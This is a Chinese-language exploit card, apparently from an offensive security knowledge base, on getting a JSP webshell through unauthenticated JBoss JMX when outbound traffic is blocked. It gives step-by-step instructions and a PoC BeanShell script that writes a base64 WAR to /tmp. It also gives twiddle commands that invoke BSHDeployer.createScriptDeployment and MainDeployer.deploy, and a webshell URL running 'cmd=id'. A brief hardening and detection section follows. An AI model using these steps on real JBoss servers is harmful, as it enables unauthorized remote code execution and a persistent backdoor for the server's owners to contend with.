---
id: web-java-component-jboss-bshdeployer-beanshell-local-war-deploy
title: JBoss BSHDeployer BeanShell 脚本写本地 WAR：服务器出站被防火墙阻断时，createScriptDeployment 落盘 base64 WAR 再 MainDeployer.deploy file:/tmp/shell.war
type: scenario
domain: web
path: web/java/component
technique: jboss-bshdeployer-beanshell-write-local-war-deploy
tags:
- java
- jboss
- jmx
- beanshell
- bshdeployer
- war-deploy
- webshell
- firewall-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1536
  verified_at: '2026-12-22T14:51:44+08:00'
  notes: 已对照原文及关键截图核对；createScriptDeployment 与 BeanShell 落盘步骤与原文一致
url: /docs/web/java/component/web-java-component-jboss-bshdeployer-beanshell-local-war-deploy/
draft: false
kb_aliases:
- JBoss BSHDeployer 写文件
- createScriptDeployment BeanShell
- BeanShell 脚本 落地 war
- jboss.deployer:service=BSHDeployer
- 'MainDeployer deploy file:'
- JBoss 出站被防火墙阻断 部署
- JBoss BeanShellDeployer
---

## 一句话结论

当 JBoss 服务器因防火墙不能访问外部 HTTP（无法让 MainDeployer 远程拉取 WAR）时，可调用 `jboss.deployer:service=BSHDeployer` 的 `createScriptDeployment(String bshScript, String scriptName)`：BSHDeployer 把 BeanShell 脚本当作部署单元安装并执行，脚本里用 `sun.misc.BASE64Decoder` 把 base64 的 WAR 写到服务器本地（如 `/tmp/shell.war`，Windows 为 `C:\WINDOWS\TEMP`），再用 `MainDeployer.deploy("file:/tmp/shell.war")` 部署本地文件，从而绕过出站限制拿到 JSP webshell。

## 原理

- **出站限制**：经 JMX/RMI 调用 MainDeployer.deploy(url) 需要 JBoss 主动发起对攻击者 HTTP 服务器的连接（server-initiated）；很多配置中防火墙只允许客户端发起连接（client-initiated），JBoss 出站被阻断。所以 WAR 必须先落到服务器本地。
- **BSHDeployer**：JBoss 的 deployer 体系按组件类型把部署交给 SubDeployer；`BSHDeployer` 负责 `.bsh`（BeanShell 脚本）部署，脚本安装后自动执行。BeanShell 语法兼容 Java、运行在 JRE 上、无需编译。
- **写文件原语**：`createScriptDeployment(String bshScript, String scriptName)` 的第一个参数是脚本内容（字符串）；脚本用 `BASE64Decoder.decodeBuffer(val)` 还原 WAR 字节流并 `FileOutputStream` 写入本地路径，从而在"不能直接上传文件"的 JBoss 上获得任意文件写。
- **本地 URL 部署**：`org.jboss.deployment.MainDeployer.deploy` 的 urlspec 支持 `file:` URL；调用 `jboss.system:service=MainDeployer deploy file:/tmp/shell.war` 即部署本地 WAR，随后访问 JSP webshell。
- **调用通道**：原文用 twiddle（RMI/JNDI）执行 invoke；Web Console Invoker 也可发同样的调用（见关联卡）。
- **为什么成立**：BeanShell 脚本在 JBoss JVM 内执行，拥有 JBoss 进程的文件写权限；部署器对本地 file: URL 的信任与远程 URL 相同。

## 触发条件

- JBoss 的 JMX 通道（RMI twiddle、Web Console Invoker 等）未授权可调用 MBean（能 invoke BSHDeployer 与 MainDeployer）。
- JBoss 进程对目标目录（/tmp、C:\WINDOWS\TEMP 等）有写权限。
- JBoss 服务器无法出站（否则直接用远程 URL 部署更简单）。
- 已构造含 JSP webshell 的 WAR，并完成 base64 编码。

## 利用步骤

1. 准备 `shell.war`，base64 编码。
2. 写 `shell.bsh`：import FileOutputStream 与 sun.misc.BASE64Decoder，`String val = "<base64>";` 解码后 `new FileOutputStream("/tmp/shell.war")` 写入（Windows 改 `C:\WINDOWS\TEMP\shell.war`）。
3. 调用 BSHDeployer：`./twiddle.sh -s <host> invoke jboss.deployer:service=BSHDeployer createScriptDeployment "<脚本内容>" shell.bsh`（原文用反引号 `cat shell.bsh` 把脚本内容嵌入命令）；成功后返回 `file:/tmp/shell.bsh55918.bsh`。
4. 部署本地 WAR：`./twiddle.sh -s <host> invoke jboss.system:service=MainDeployer deploy file:/tmp/shell.war`。
5. 访问 `http://<host>:8080/shell/shell.jsp?cmd=id`。

## PoC

```java
// shell.bsh（BeanShell 脚本，由 BSHDeployer 执行）
import java.io.FileOutputStream;
import sun.misc.BASE64Decoder;

// Base64 encoded shell.war
String val = "UEsDBBQACA[...]AAAAA";
BASE64Decoder decoder = new BASE64Decoder();
byte[] byteval = decoder.decodeBuffer(val);
FileOutputStream fs = new FileOutputStream("/tmp/shell.war");
fs.write(byteval);
fs.close();
```

```bash
# 通过 twiddle（RMI/JNDI 通道）创建并执行 BeanShell 部署
./twiddle.sh -s <jboss-host> invoke jboss.deployer:service=BSHDeployer createScriptDeployment "`cat shell.bsh`" shell.bsh
# 返回：file:/tmp/shell.bsh55918.bsh

# 部署本地文件
./twiddle.sh -s <jboss-host> invoke jboss.system:service=MainDeployer deploy file:/tmp/shell.war
```

## 变体与关联

- 变体：调用通道可换成 Web Console Invoker（`webconsole_invoker.rb -i createScriptDeployment ...`），见 [[web-java-component-jboss-web-console-invoker-jmxinvokerservlet-mbean-invoke]]。
- 变体：Windows 上落盘路径用 `C:\WINDOWS\TEMP`。
- 变体：BSHDeployer 本身能执行任意 BeanShell（Java 代码），不限于写 WAR，也可直接执行命令。
- 关联：[[web-java-component-jboss-twiddle-rmi-jmx-maindeployer-war-deploy]]（RMI 通道与远程 URL 部署）、[[web-java-component-jboss-jmx-console-deploymentfilerepository-store-jsp-write]]（另一种"JBoss 自己写文件"的 MBean）。
- 边界：需要能调用 BSHDeployer（存在且未受认证保护）；目标若移除 BSHDeployer 或沙箱化 BeanShell 则不成立。

## 检测与防御

- 加固：JMX 通道启用认证并绑定管理网段；移除或禁用 BSHDeployer（`deploy/bsh-deployer.xml`）等不必要的 deployer。
- 检测：JMX 审计中出现 createScriptDeployment 调用；`/tmp` 或临时目录出现 .war/.bsh 文件；webapps 非预期部署。
- 检测（文件）：服务器上残留 `*.bsh` 临时文件（如 `shell.bsh55918.bsh`）。
